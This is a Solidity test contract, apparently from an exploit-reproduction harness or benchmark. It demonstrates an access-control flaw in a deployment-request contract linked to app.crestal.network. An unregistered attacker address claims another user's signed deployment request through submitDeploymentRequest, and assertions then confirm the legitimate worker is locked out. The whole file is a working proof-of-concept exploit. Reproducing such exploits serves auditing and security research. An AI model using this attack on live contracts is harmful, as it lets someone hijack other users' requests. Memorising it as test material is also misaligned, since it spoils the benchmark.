// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L13_r1 is ExhibitHarness {
    uint256 private constant SIGNER_PK = 0xA11CE;
    address private constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address private constant ATTACKER = address(0xBEEF);
    string private constant SERVER_URL = "app.crestal.network";

    function _signedCreate(bytes32 projectId, string memory proposal) private returns (bytes32) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(ATTACKER);
        return blueprint.createProjectIDAndDeploymentRequestWithSig(projectId, proposal, SERVER_URL, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Normal worker registration.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Before: a fresh signed request can be claimed by the legitimate worker.
        bytes32 projectA = keccak256("projectA");
        bytes32 requestA = _signedCreate(projectA, "proposalA");
        bytes memory claimA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectA, requestA
        );
        vm.prank(WORKER);
        bool okBefore = _probe("legitWorkerClaim", address(blueprint), claimA);
        assertTrue(okBefore, "legitimate worker should claim fresh request");

        // After: attacker relays another signed request and immediately claims it unregistered.
        bytes32 projectB = keccak256("projectB");
        bytes32 requestB = _signedCreate(projectB, "proposalB");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectB, requestB);

        bytes memory claimB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectB, requestB
        );
        vm.prank(WORKER);
        bool okAfter = _probe("legitWorkerClaim", address(blueprint), claimB);
        assertFalse(okAfter, "legitimate worker should be blocked after attacker claim");
    }
}
